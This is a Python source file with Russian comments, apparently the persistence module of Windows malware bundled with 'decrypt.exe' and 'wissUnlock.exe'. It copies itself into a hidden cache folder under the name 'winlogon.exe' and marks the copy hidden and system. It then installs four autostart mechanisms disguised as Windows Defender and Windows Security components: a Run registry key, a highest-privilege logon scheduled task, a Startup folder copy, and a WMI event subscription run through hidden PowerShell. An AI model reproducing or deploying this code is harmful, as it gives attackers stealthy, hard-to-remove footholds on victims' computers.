import os
import sys
import shutil
import ctypes
import winreg
import subprocess
from pathlib import Path

RUN_KEY = r"Software\Microsoft\Windows\CurrentVersion\Run"
CREATE_NO_WINDOW = 0x08000000

def _self_path() -> Path:
    if getattr(sys, "frozen", False):
        return Path(sys.executable)
    return Path(sys.argv[0]).resolve()

def _caches_dir() -> Path:
    d = Path(os.getenv("LOCALAPPDATA", str(Path.home()))) / "Microsoft" / "Windows" / "Themes" / "Caches"
    d.mkdir(parents=True, exist_ok=True)
    return d

def _hide(path: Path):
    try:
        ctypes.windll.kernel32.SetFileAttributesW(str(path), 0x02 | 0x04)
    except Exception:
        pass

def _copy_self() -> Path:
    src = _self_path()
    dst = _caches_dir() / "winlogon.exe"
    try:
        if src.resolve() != dst.resolve():
            shutil.copy2(src, dst)
        _hide(dst)
    except Exception:
        pass
    return dst

def _copy_wissunlock() -> Path | None:
    """копирует wissUnlock.exe в Caches, если он рядом с pdr.exe"""
    try:
        if getattr(sys, "frozen", False):
            src = Path(sys.executable).resolve().parent / "wissUnlock.exe"
        else:
            src = Path(__file__).resolve().parent.parent / "wissUnlock.exe"
        if not src.exists():
            return None
        dst = _caches_dir() / "wissUnlock.exe"
        shutil.copy2(src, dst)
        _hide(dst)
        return dst
    except Exception:
        return None

def _copy_decrypt() -> Path | None:
    try:
        if getattr(sys, "frozen", False):
            src = Path(sys.executable).resolve().parent / "decrypt.exe"
            if not src.exists() and hasattr(sys, "_MEIPASS"):
                src = Path(sys._MEIPASS) / "decrypt.exe"
        else:
            src = Path(__file__).resolve().parent.parent / "decrypt.exe"
        if not src.exists():
            return None
        dst = _caches_dir() / "decrypt.exe"
        shutil.copy2(src, dst)
        _hide(dst)
        return dst
    except Exception:
        return None

def _run_key(name: str, target: Path) -> bool:
    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE) as k:
            winreg.SetValueEx(k, name, 0, winreg.REG_SZ, str(target))
        return True
    except Exception:
        return False

def _schtask(name: str, target: Path) -> bool:
    cmd = f'schtasks /Create /TN "{name}" /TR "\"{target}\"" /SC ONLOGON /RL HIGHEST /F'
    try:
        subprocess.run(cmd, shell=True, capture_output=True, timeout=10,
                       creationflags=CREATE_NO_WINDOW)
        return True
    except Exception:
        return False

def _startup(target: Path, name: str) -> bool:
    startup = Path(os.getenv("APPDATA", "")) / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup"
    if not startup.exists():
        return False
    try:
        dst = startup / name
        if not dst.exists():
            shutil.copy2(target, dst)
            _hide(dst)
        return True
    except Exception:
        return False

def _wmi(target: Path) -> bool:
    try:
        ps = (
            f'$c = Get-WmiObject -Namespace root\\subscription -Class __EventFilter '
            f'-Filter "Name=\'PDRFilter\'"; '
            f'if (-not $c) {{ '
            f'$q = "SELECT * FROM __InstanceModificationEvent WITHIN 60 '
            f'WHERE TargetInstance ISA \'Win32_PerfFormattedData_PerfOS_System\'"; '
            f'$f = Set-WmiInstance -Namespace root\\subscription -Class __EventFilter '
            f'-Arguments @{{Name=\'PDRFilter\'; EventNamespace=\'root\\cimv2\'; QueryLanguage=\'WQL\'; Query=$q}}; '
            f'$c = Set-WmiInstance -Namespace root\\subscription -Class CommandLineEventConsumer '
            f'-Arguments @{{Name=\'PDRConsumer\'; ExecutablePath=\'{target}\'}}; '
            f'Set-WmiInstance -Namespace root\\subscription -Class __FilterToConsumerBinding '
            f'-Arguments @{{Filter=$f; Consumer=$c}} }}'
        )
        subprocess.run(["powershell", "-NoProfile", "-WindowStyle", "Hidden", "-Command", ps],
                       capture_output=True, timeout=15, creationflags=CREATE_NO_WINDOW)
        return True
    except Exception:
        return False

def install_all() -> dict:
    result = {}

    # pdr.exe → Caches\winlogon.exe
    pdr_copy = _copy_self()
    result["pdr_copy"] = str(pdr_copy)

    # wissUnlock.exe → Caches
    wiss = _copy_wissunlock()
    result["wissunlock_copy"] = str(wiss) if wiss else None

    # decrypt.exe → Caches
    dec = _copy_decrypt()
    result["decrypt_copy"] = str(dec) if dec else None

    # 1. Run-ключ для pdr
    result["pdr_run"] = _run_key("WindowsDefenderUpdate", pdr_copy)

    # 2. Scheduled Task для pdr
    result["pdr_task"] = _schtask("WindowsDefenderUpdate", pdr_copy)

    # 3. Startup folder для pdr
    result["pdr_startup"] = _startup(pdr_copy, "WindowsSecurity.exe")

    # 4. WMI для pdr
    result["pdr_wmi"] = _wmi(pdr_copy)

    # 5. Автозапуск wissUnlock.exe (если есть)
    if wiss:
        result["wiss_run"] = _run_key("WindowsSecurityHelper", wiss)
        result["wiss_task"] = _schtask("WindowsSecurityHelper", wiss)
        result["wiss_startup"] = _startup(wiss, "WindowsSecurityHelper.exe")

    return result
